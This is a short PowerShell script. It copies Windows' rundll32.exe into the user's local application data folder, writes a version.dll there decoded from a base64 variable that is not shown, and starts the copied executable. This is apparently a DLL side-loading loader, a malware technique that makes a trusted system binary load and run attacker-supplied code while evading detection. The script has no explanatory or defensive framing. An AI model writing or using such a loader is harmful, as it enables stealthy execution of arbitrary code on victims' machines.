$system = [Environment]::GetFolderPath('System')
$data = [Environment]::GetFolderPath('LocalApplicationData')
$src = Join-Path $system 'rundll32.exe'
$dst = Join-Path $data 'rundll32.exe'
Copy-Item $src $dst
$dll = Join-Path $data 'version.dll'
[IO.File]::WriteAllBytes($dll, [Convert]::FromBase64String($blob))
Start-Process $dst
